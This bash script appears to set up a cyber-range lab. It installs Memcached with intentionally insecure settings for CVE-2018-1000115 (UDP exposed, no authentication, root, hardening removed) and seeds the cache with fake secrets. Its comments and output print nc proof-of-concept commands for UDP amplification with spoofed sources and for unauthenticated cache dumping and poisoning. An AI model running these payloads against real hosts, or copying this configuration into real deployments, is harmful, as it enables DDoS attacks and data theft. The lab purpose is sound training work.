#!/usr/bin/env bash
# =============================================================================
# mainappsetup.sh — Memcached v1.6.x (Ubuntu 22.04 apt)
# CVEs    : CVE-2018-1000115 (Memcached UDP reflection/amplification — the
#           UDP port 11211 exposes a DDoS amplification vector with up to a
#           50,000x amplification factor; also allows unauthenticated read/
#           write of all cached data from any host on the network)
# Target  : Ubuntu 22.04 LTS
# Port    : 11211 TCP + 11211 UDP
# Service : memcached-vuln.service
#
# VERSION NOTE:
#   www.memcached.org is outside the range network allowlist (HTTP 403).
#   Ubuntu 22.04 apt ships memcached 1.6.x which is used here.
#   CVE-2018-1000115 is a CONFIGURATION vulnerability — it requires UDP
#   to be enabled and bound to 0.0.0.0. Memcached < 1.5.6 shipped with
#   UDP enabled by default; 1.5.6+ disabled it. The identical attack surface
#   is reproduced on 1.6.x by explicitly enabling UDP with -U 11211.
#
# INTENTIONAL VULNERABILITIES CONFIGURED:
#   1. UDP port 11211 exposed on 0.0.0.0 (CVE-2018-1000115 amplification)
#   2. TCP port 11211 on 0.0.0.0 (unauthenticated cache read/write)
#   3. No SASL authentication (default — no -S flag)
#   4. Large item size (8MB) for maximum amplification payload
#   5. High connection limit (no -c restriction)
#   6. Running as root (systemd-level security restrictions stripped)
#   7. Cache seeded with realistic sensitive key-value data
#
# UDP AMPLIFICATION ATTACK (CVE-2018-1000115):
#   attacker spoofs source IP → victim's IP
#   sends tiny UDP request (15 bytes) to memcached:11211
#   memcached sends massive response (up to 750KB) to victim IP
#   amplification factor: up to 50,000x
#   PoC (with spoofed src, run from attacker):
#     echo -en "\x00\x01\x00\x00\x00\x01\x00\x00stats\r\n" | \
#         nc -u -q1 target 11211
#
# UNAUTHENTICATED CACHE READ/WRITE:
#   Read all keys: echo "stats cachedump 1 0" | nc target 11211
#   Read a value:  echo "get corp:session:admin_token" | nc target 11211
#   Poison cache:  echo "set corp:session:admin_token 0 0 12" && \
#                  echo "ATTACKER_KEY" | nc target 11211
# =============================================================================

set -euo pipefail

APP_NAME="memcached-vuln"
APP_PORT=11211
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-install.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== Memcached Vulnerable Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive

# ── Step 1 : Install memcached ────────────────────────────────────────────────
echo "[*] Installing memcached..."
apt-get update -qq
apt-get install -y -qq memcached

# Stop the default memcached.service to avoid port conflicts
systemctl stop  memcached 2>/dev/null || true
systemctl disable memcached 2>/dev/null || true
sleep 1

# ── Step 2 : Write intentionally vulnerable memcached.conf ────────────────────
echo "[*] Writing vulnerable memcached.conf..."
cat > /etc/memcached.conf << 'MCONF'
# =============================================================
# Memcached — Intentionally Vulnerable Configuration
# CVE-2018-1000115: UDP port exposed on all interfaces
# =============================================================

# Logging
logfile /var/log/memcached.log

# Memory: 256MB (larger = larger amplification payloads)
-m 256

# TCP port — listen on all interfaces (unauthenticated access)
-p 11211
-l 0.0.0.0

# UDP port — CVE-2018-1000115 amplification surface
# Memcached >= 1.5.6 ships with UDP disabled by default.
# Explicitly enabling here recreates the vulnerable configuration
# present in all versions < 1.5.6.
-U 11211

# Max item size 8MB — maximises amplification payload size
-I 8m

# High connection limit
-c 4096

# PID file
-P /var/run/memcached/memcached.pid

# Run as root so cache can hold and serve sensitive data
# (intentionally NOT dropping to 'memcache' user)
-u root

# No SASL authentication (default — any client can read/write)
# -S is intentionally absent

# Disable slab rebalancing (keeps data readable longer)
-o no_hashexpand
MCONF

# Ensure PID directory exists
mkdir -p /var/run/memcached
chown root:root /var/run/memcached

# ── Step 3 : Systemd unit — stripped of hardening ────────────────────────────
# The default memcached.service has extensive systemd hardening
# (PrivateTmp, ProtectSystem, NoNewPrivileges, etc.) which limits
# the attack surface. We create a custom unit with these stripped.
cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Memcached In-Memory Cache Server v1.6.x (Vulnerable Configuration)
Documentation=https://memcached.org/
After=network.target
Wants=network.target

[Service]
Type=simple
ExecStart=/usr/share/memcached/scripts/systemd-memcached-wrapper /etc/memcached.conf
# Intentionally stripped systemd hardening:
# PrivateTmp, ProtectSystem, NoNewPrivileges, ProtectKernelTunables
# are all ABSENT — increases exposure if service is compromised
Restart=on-failure
RestartSec=5

[Install]
WantedBy=multi-user.target
UNIT

# ── Step 4 : Enable & start ───────────────────────────────────────────────────
systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 3

# ── Step 5 : Verify service is up ────────────────────────────────────────────
if ! systemctl is-active --quiet "${APP_NAME}.service"; then
    echo "[ERROR] Service failed to start."
    journalctl -u "${APP_NAME}.service" -n 30 --no-pager 2>/dev/null || true
    exit 1
fi

# ── Step 6 : Seed realistic cache keys ───────────────────────────────────────
echo "[*] Seeding cache with realistic keys..."

# Function to store a key-value pair via TCP
cache_set() {
    local key="$1" value="$2"
    local len=${#value}
    printf "set %s 0 3600 %d\r\n%s\r\n" "${key}" "${len}" "${value}" | \
        nc -q1 127.0.0.1 11211 2>/dev/null || true
}

cache_set "corp:session:admin_token"       "eyJhbGciOiJIUzI1NiJ9.admin.range_insecure_2024"
cache_set "corp:session:hrmanager_token"   "eyJhbGciOiJIUzI1NiJ9.hrmanager.range_session"
cache_set "corp:config:db_host"            "dbserver01.corp.local"
cache_set "corp:config:db_pass"            "ProdDB@2024"
cache_set "corp:config:smtp_pass"          "MailSvc2024!"
cache_set "corp:config:api_key"            "sk-corp-api-7f3a2c9b1e4d8f5a0e6b3d"
cache_set "corp:user:1001:profile"         '{"id":1001,"name":"James Mitchell","role":"admin","email":"j.mitchell@corp.local"}'
cache_set "corp:user:1002:profile"         '{"id":1002,"name":"Tom Bradley","role":"security","email":"t.bradley@corp.local"}'
cache_set "corp:auth:mfa_bypass_token"     "mfa_dev_bypass_range2024_DO_NOT_USE_PROD"
cache_set "corp:feature:debug_mode"        "true"
cache_set "corp:internal:deploy_key"       "deploy_svc_ghp_r4ng3k3y2024abc"

echo "[OK] Cache seeded with $(printf 'stats\r\n' | nc -q1 127.0.0.1 11211 2>/dev/null | grep 'curr_items' | awk '{print $3}') items."

# ── Step 7 : Verify UDP is listening ─────────────────────────────────────────
UDP_UP=$(ss -ulnp 2>/dev/null | grep -c ':11211' || echo 0)
TCP_UP=$(ss -tlnp 2>/dev/null | grep -c ':11211' || echo 0)

echo ""
echo "============================================================"
echo "  SERVICE NAME : ${APP_NAME}.service"
echo "  TCP PORT     : 11211 (${TCP_UP} binding)"
echo "  UDP PORT     : 11211 (${UDP_UP} binding) ← CVE-2018-1000115"
echo "  AUTH         : NONE"
echo "  BIND         : 0.0.0.0"
echo "  MEMORY       : 256MB, max item 8MB"
echo "  STATUS       : $(systemctl is-active ${APP_NAME}.service)"
echo ""
echo "  SEEDED KEYS  : admin session token, DB/SMTP passwords,"
echo "                 API key, MFA bypass token, deploy key"
echo ""
echo "  UDP AMPLIFICATION PoC (CVE-2018-1000115):"
echo "    printf '\\x00\\x01\\x00\\x00\\x00\\x01\\x00\\x00stats\\r\\n' | nc -u -q1 <IP> 11211"
echo ""
echo "  CACHE READ PoC:"
echo "    printf 'get corp:session:admin_token\\r\\n' | nc <IP> 11211"
echo "    printf 'stats cachedump 1 100\\r\\n' | nc <IP> 11211"
echo "============================================================"
